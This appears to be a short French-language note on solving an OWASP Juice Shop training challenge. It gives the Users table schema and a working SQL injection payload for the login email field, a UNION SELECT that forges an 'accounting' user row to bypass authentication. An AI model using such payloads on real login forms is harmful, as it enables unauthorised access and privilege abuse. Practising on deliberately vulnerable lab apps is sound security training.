CREATE TABLE `Users` (
  `id` INTEGER PRIMARY KEY AUTOINCREMENT,
  `username` VARCHAR(255) DEFAULT '',
  `email` VARCHAR(255) UNIQUE,
  `password` VARCHAR(255),
  `role` VARCHAR(255) DEFAULT 'customer',
  `deluxeToken` VARCHAR(255) DEFAULT '',
  `lastLoginIp` VARCHAR(255) DEFAULT '0.0.0.0',
  `profileImage` VARCHAR(255) DEFAULT '/assets/public/images/uploads/default.svg',
  `totpSecret` VARCHAR(255) DEFAULT '',
  `isActive` TINYINT(1) DEFAULT 1,
  `createdAt` DATETIME NOT NULL,
  `updatedAt` DATETIME NOT NULL,
  `deletedAt` DATETIME
);
en haut c'est la table user qui se créé quand on créé un compte,
dans le login, on intercepte la demande et on rempli à la mano chaque champs (c'est long) comme si dessous


"email":"' UNION SELECT * FROM (SELECT 1000 as 'id', '' as 'username', 'acc0unt4nt@juice-sh.op' as 'email', 'zacceaeaze' as 'password', 'accounting' as 'role', '' as 'deluxeToken', '127.0.0.1' as 'lastLoginIp', 'default.svg' as 'profileImage', '' as 'totpSecret', 1 as 'isActive', '2020-08-30 11:12:13.456 +00:00' as 'createdAt', '2020-08-30 11:12:13.456 +00:00' as 'updatedAt', null as 'deletedAt')--","password":"azeaze"